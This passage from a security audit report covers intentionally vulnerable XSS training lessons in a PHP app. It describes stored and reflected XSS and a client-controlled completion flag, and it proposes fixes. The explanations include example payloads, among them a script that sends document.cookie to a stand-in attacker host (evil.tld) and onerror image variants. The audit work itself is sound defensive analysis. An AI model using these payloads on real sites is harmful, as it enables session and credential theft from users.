        if (isset($_POST['submit'])) {
            $this->addMessage($_POST['message']);
        }
...
        $allMessages = $this->getMessages();
        if ($allMessages) {     //If there are some messages
            foreach ($allMessages as $message) {
                $this->htmlContent .= "<li>$message[message]</li>";
            }
        }
```
- **Explanation**: The `message` POST parameter is stored verbatim in the `lesson_XSS2_messages` table (parameterised INSERT at line 111 prevents SQLi but not HTML injection) and is later concatenated directly into `$this->htmlContent`, which is emitted as raw page markup. Any HTML/JavaScript in a stored message is therefore reflected unescaped into the response body. An attacker can post a payload such as `<script>document.location='https://evil.tld/?c='+document.cookie</script>` (or an `<img src=x onerror=...>` variant to survive simple filters); the payload persists in the database and executes in the browser of every user who later loads this lesson page — including an authenticated administrator. This yields session/cookie theft, CSRF-token harvesting, arbitrary actions performed as the victim, page defacement and credential-phishing forms injected into a trusted origin. The fix is context-aware output encoding, e.g. `htmlContent .= "<li>" . htmlspecialchars($message['message'], ENT_QUOTES, 'UTF-8') . "</li>";` (plus input validation on length/content).

### [LOW] Lesson completion state controlled by a client-supplied parameter
- **File**: `challenges/single/XSS2/index.php:68`
- **CWE**: CWE-807 / CWE-639 (reliance on untrusted client input for a state change)
- **Evidence**:
```php
        if (isset($_POST['success'])) {     // If the submission is correct
            $this->setCompleted(true);
            $this->deleteMessages();    // Delete the messages so that it doesn't keep looping
        }
```
- **Explanation**: The "completed" flag for the lesson is set purely from the presence of an attacker-controllable request parameter (`success`), with no server-side verification that a valid answer/submission occurred. Anyone who can reach this endpoint can mark the exercise complete (and trigger `deleteMessages()`, wiping other users' pending lesson data) by simply submitting `success=1`, bypassing the intended verification logic. Completion should be derived from a server-side check of the submitted answer rather than from a request parameter.

## challenges/single/XSS3/index.php

### [HIGH] Reflected Cross-Site Scripting via unsanitized `$_POST['message']`

- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
        if (isset($_POST['submit'])) {
            $this->addMessage($_POST['message']);
        }
```
- **Explanation**: The raw value of the `message` request parameter is taken directly from the request and pushed into the lesson's message buffer with no validation, encoding, or context-appropriate escaping (`htmlspecialchars`/`htmlspecialchars_decode` are never applied, and no CSP or output-encoding layer is used anywhere in the flow). `BaseLesson::addMessage()` simply accumulates the string, and the accumulated message is later echoed into the rendered lesson HTML, so an attacker-supplied payload such as `<img src=x onerror=alert(document.cookie)>` is executed in the victim's browser. The victim only needs to be tricked into submitting the form (a CSRF-style auto-submitting page or a link to an attacker-controlled form works, since no anti-CSRF token is checked before `submit` is honoured). Successful exploitation yields execution of arbitrary JavaScript in the WebGoat session origin: theft of the session cookie/`JSESSIONID`, forged in-lesson actions (e.g. calling the `success` parameter to mark the lesson complete on the victim's behalf), defacement, and phishing of credentials inside the trusted page. Because this is a DOM-XSS lesson the page additionally runs attacker-relevant JavaScript that manipulates the DOM from URL data, which widens the injection surface but does not mitigate the reflected path shown here.
